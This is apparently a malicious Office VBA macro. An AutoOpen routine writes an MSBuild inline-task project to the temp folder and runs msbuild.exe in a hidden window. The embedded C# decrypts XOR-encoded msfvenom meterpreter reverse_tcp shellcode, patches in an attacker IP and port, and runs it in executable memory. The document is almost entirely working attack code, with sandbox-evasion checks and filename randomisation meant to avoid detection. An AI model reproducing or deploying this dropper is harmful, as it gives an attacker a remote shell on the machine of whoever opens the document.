Sub AutoOpen()
    ' ===== MODIFY TARGET IP AND PORT HERE =====
    Dim targetIP As String
    Dim targetPort As Integer
    targetIP = "192.168.45.223"
    targetPort = 443
    ' ==========================================

    ' XOR key must match the key used during msfvenom generation
    Dim xorKey As String
    xorKey = "OsEp2026!"

    ' Architecture detection: 64-bit Office uses Framework64
    Dim msbuildPath As String
    #If Win64 Then
        msbuildPath = "C:\Windows\Microsoft.NET\Framework64\v4.0.30319\msbuild.exe"
    #Else
        msbuildPath = "C:\Windows\Microsoft.NET\Framework\v4.0.30319\msbuild.exe"
    #End If

    ' Randomized filename to avoid static IOC signatures
    Dim tmpPath As String
    tmpPath = Environ("TEMP") & "\" & RandomString(8) & ".csproj"

    ' Write the MSBuild inline task project
    WriteCsproj tmpPath, targetIP, targetPort, xorKey

    ' Execute msbuild in a hidden window
    Shell msbuildPath & " " & Chr(34) & tmpPath & Chr(34), vbHide
End Sub

Function RandomString(ByVal length As Integer) As String
    Dim chars As String, i As Integer
    Randomize
    chars = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789"
    For i = 1 To length
        RandomString = RandomString & Mid(chars, Int(Rnd * Len(chars)) + 1, 1)
    Next i
End Function

Sub WriteCsproj(ByVal filePath As String, ByVal ip As String, ByVal port As Integer, ByVal xorKey As String)
    Dim fso As Object, ts As Object
    Set fso = CreateObject("Scripting.FileSystemObject")
    Set ts = fso.CreateTextFile(filePath, True)

    ts.WriteLine "<Project ToolsVersion=""4.0"" xmlns=""http://schemas.microsoft.com/developer/msbuild/2003"">"
    ts.WriteLine "  <Target Name=""Run"">"
    ts.WriteLine "    <MetTcp />"
    ts.WriteLine "  </Target>"
    ts.WriteLine "  <UsingTask TaskName=""MetTcp"" TaskFactory=""CodeTaskFactory"" AssemblyFile=""C:\Windows\Microsoft.Net\Framework\v4.0.30319\Microsoft.Build.Tasks.v4.0.dll"">"
    ts.WriteLine "    <Task>"
    ts.WriteLine "      <Reference Include=""System"" />"
    ts.WriteLine "      <Code Type=""Class"" Language=""cs"">"
    ts.WriteLine "        <![CDATA["

    ts.WriteLine "using System;"
    ts.WriteLine "using Microsoft.Build.Framework;"
    ts.WriteLine "using Microsoft.Build.Utilities;"
    ts.WriteLine "using System.Runtime.InteropServices;"
    ts.WriteLine "using System.Net;"
    ts.WriteLine "using System.Text;"
    ts.WriteLine ""
    ts.WriteLine "public class MetTcp : Task, ITask {"
    ts.WriteLine "    [DllImport(""kernel32.dll"")] static extern IntPtr VirtualAlloc(IntPtr a, uint s, uint t, uint p);"
    ts.WriteLine "    [DllImport(""kernel32.dll"")] static extern IntPtr CreateThread(IntPtr a, uint b, IntPtr c, IntPtr d, uint e, IntPtr f);"
    ts.WriteLine "    [DllImport(""kernel32.dll"")] static extern uint WaitForSingleObject(IntPtr h, uint ms);"
    ts.WriteLine "    [DllImport(""kernel32.dll"")] static extern void Sleep(uint ms);"
    ts.WriteLine "    [DllImport(""kernel32.dll"")] static extern IntPtr VirtualAllocExNuma(IntPtr h, IntPtr a, uint s, uint t, uint p, uint n);"
    ts.WriteLine "    [DllImport(""kernel32.dll"")] static extern IntPtr GetCurrentProcess();"
    ts.WriteLine ""
    ts.WriteLine "    static string targetIP = """ & ip & """;"
    ts.WriteLine "    static int targetPort = " & port & ";"
    ts.WriteLine "    static string xorKey = """ & xorKey & """;"
    ts.WriteLine ""
    ts.WriteLine "    static int FindBytes(byte[] src, byte[] pat) {"
    ts.WriteLine "        for (int i = 0; i <= src.Length - pat.Length; i++) {"
    ts.WriteLine "            bool ok = true;"
    ts.WriteLine "            for (int j = 0; j < pat.Length; j++)"
    ts.WriteLine "                if (src[i + j] != pat[j]) { ok = false; break; }"
    ts.WriteLine "            if (ok) return i;"
    ts.WriteLine "        }"
    ts.WriteLine "        return -1;"
    ts.WriteLine "    }"
    ts.WriteLine ""
    ts.WriteLine "    public static void Main() {"
    ts.WriteLine "        IPAddress ip;"
    ts.WriteLine "        if (!IPAddress.TryParse(targetIP, out ip)) return;"
    ts.WriteLine "        if (targetPort < 1 || targetPort > 65535) return;"
    ts.WriteLine "        int port = targetPort;"
    ts.WriteLine ""
    ts.WriteLine "        var t1 = DateTime.Now;"
    ts.WriteLine "        Sleep(5000);"
    ts.WriteLine "        if ((DateTime.Now - t1).TotalSeconds < 4.5) return;"
    ts.WriteLine ""
    ts.WriteLine "        if (VirtualAllocExNuma(GetCurrentProcess(), IntPtr.Zero, 0x1000, 0x3000, 0x4, 0) == IntPtr.Zero) return;"
    ts.WriteLine ""

    ' XOR-encrypted shellcode generated with:
    '   msfvenom -p windows/meterpreter/reverse_tcp LHOST=17.17.17.17 LPORT=8738 EXITFUNC=thread --encrypt xor --encrypt-key 'OsEp2026!' -f csharp
    ts.Write "        byte[] enc = {"
    ts.Write "0xb3,0x9b,0xca,0x70,0x32,0x30,0x52,0x07,0xf3,0x2b,0xf8,0x17,0x40,0xb9,0x62,0x3e,0xbf,0xc4,0xc4,0x21,0x51,0x41,0xcd,0xbb,0x40,0x1e,0x2e,0xf8,0x39,0x63,0x41,0xf2,0x9c,0x0e,0x57,0x5d,0x4d,0x5f,0x65,0xb1,0xfd,0x3d,0x33,0xf1,0x68,0x3a,0x9c,0x17,0x27,0xb9,0x62,0x22,0xbd,0x63,0x73,0x72,0x95,0xfb,0x72,0x48,0xb7,0xf6,0x55,0x03,0x72,0x95,0x20,0xb9,0x68,0x12,0x37,0xf2,0xc4,0x3b,0x5d,0xf5,0xfb,0x44,0x0e,0x07,0xde,0x06,0xf8,0x71,0xfb,0x33,0xe6,0x03,0xf6,0x8d,0x8e,0xbc,0x48,0x71,0xf5,0x08,0xd2,0x43,0xd5,0x4c,0x0e,0xbd,0x4b,0x4f,0x14,0x47,0xd6,0x79,0xc4,0x2b,0x61,0x71,0xe1,0x56,0xb9,0x3a,0x6a,0xc4,0x2b,0x59,0x71,0xe1,0xbb,0x36,0xbd,0x20,0x9f,0xfa,0x01,0x54,0x16,0x6b,0x69,0x57,0x78,0x15,0x22,0xba,0x90,0x6a,0x6f,0x68,0xbd,0x33,0xa6,0xf3,0xba,0x8f,0xcd,"
    ts.Write "0x6d,0x5a,0x05,0x13,0x4f,0x73,0x2d,0x07,0x41,0x02,0x6d,0x62,0x49,0x03,0x04,0x63,0x77,0xbb,0xd8,0xcd,0xe6,0x99,0xdf,0x72,0x45,0x70,0x1b,0xf4,0x66,0x66,0x49,0x66,0xf3,0x2e,0x70,0xcd,0xe5,0x58,0x3c,0x49,0x5e,0x62,0x54,0x61,0x5a,0x32,0x32,0x14,0x03,0xc6,0x95,0x15,0x20,0x62,0x60,0x72,0x66,0x61,0x1f,0x1b,0xaf,0x7f,0xed,0xd0,0xcd,0xe3,0xb6,0x25,0x63,0x13,0x27,0x5a,0xa9,0x97,0x42,0x40,0xb0,0xa6,0xc0,0xb0,0x46,0x3a,0xcd,0x78,0x29,0x3a,0x9f,0xad,0x17,0x32,0x30,0x32,0x5c,0x21,0x25,0x77,0x13,0x27,0x5a,0x32,0xeb,0xfe,0x7e,0xb0,0xa6,0xc6,0x88,0x32,0x4e,0x04,0xbd,0x17,0x25,0x33,0x2d,0x70,0x22,0x30,0x32,0x60,0x4b,0x4f,0x1b,0x1d,0xd4,0x61,0xd5,0xcd,0xe3,0xb2,0x1c,0x19,0x45,0x26,0x61,0x67,0x5a,0x34,0xf8,0x87,0x2c,0xba,0xa5,0xb1,0xc8,"
    ts.Write "0x32,0x4b,0x09,0x17,0x1b,0x45,0x30,0x32,0x30,0x58,0x36,0x71,0x27,0x78,0x6a,0x7f,0x02,0xcf,0xe7,0x61,0x49,0x3a,0x1d,0x08,0x11,0xcd,0xe5,0x6c,0x68,0xde,0x43,0x57,0x4a,0xf5,0x42,0xcf,0xcd,0xc9,0xc8,0xd4,0x8c,0xba,0x8f,0x33,0xf3,0x1b,0xf0,0x54,0x8e,0xb0,0xfe,0x90,0x2f,0x1a,0x38,0x5e,0x87,0xda,0xce,0xd8,0x8f,0xe7,0x0c,0x34,0x4a,0x2b,0xcf,0x88,0xa5,0x05,0x37,0x8b,0x75,0x25,0x53,0x20,0x19,0x45,0x23,0xcd,0xe5};"

    ts.WriteLine ""
    ts.WriteLine "        byte[] keyBytes = Encoding.ASCII.GetBytes(xorKey);"
    ts.WriteLine "        byte[] buf = new byte[enc.Length];"
    ts.WriteLine "        for (int i = 0; i < buf.Length; i++)"
    ts.WriteLine "            buf[i] = (byte)(enc[i] ^ keyBytes[i % keyBytes.Length]);"
    ts.WriteLine ""
    ts.WriteLine "        byte[] pattern = { 0x02, 0x00, 0x22, 0x22 };"
    ts.WriteLine "        int pos = FindBytes(buf, pattern);"
    ts.WriteLine "        if (pos == -1) return;"
    ts.WriteLine "        int portOffset = pos + 2;"
    ts.WriteLine "        int ipOffset = pos - 5;   // x86 sockaddr_in layout"
    ts.WriteLine "        buf[portOffset]   = (byte)((port >> 8) & 0xFF);"
    ts.WriteLine "        buf[portOffset+1] = (byte)(port & 0xFF);"
    ts.WriteLine "        byte[] ipBytes = ip.GetAddressBytes();"
    ts.WriteLine "        Buffer.BlockCopy(ipBytes, 0, buf, ipOffset, 4);"
    ts.WriteLine ""
    ts.WriteLine "        IntPtr addr = VirtualAlloc(IntPtr.Zero, (uint)buf.Length, 0x3000, 0x40);"
    ts.WriteLine "        if (addr == IntPtr.Zero) return;"
    ts.WriteLine "        Marshal.Copy(buf, 0, addr, buf.Length);"
    ts.WriteLine "        IntPtr th = CreateThread(IntPtr.Zero, 0, addr, IntPtr.Zero, 0, IntPtr.Zero);"
    ts.WriteLine "        if (th == IntPtr.Zero) return;"
    ts.WriteLine "        WaitForSingleObject(th, 0xFFFFFFFF);"
    ts.WriteLine "    }"
    ts.WriteLine ""
    ts.WriteLine "    public override bool Execute() { Main(); return true; }"
    ts.WriteLine "}"

    ts.WriteLine "        ]]>"
    ts.WriteLine "      </Code>"
    ts.WriteLine "    </Task>"
    ts.WriteLine "  </UsingTask>"
    ts.WriteLine "</Project>"

    ts.Close
End Sub
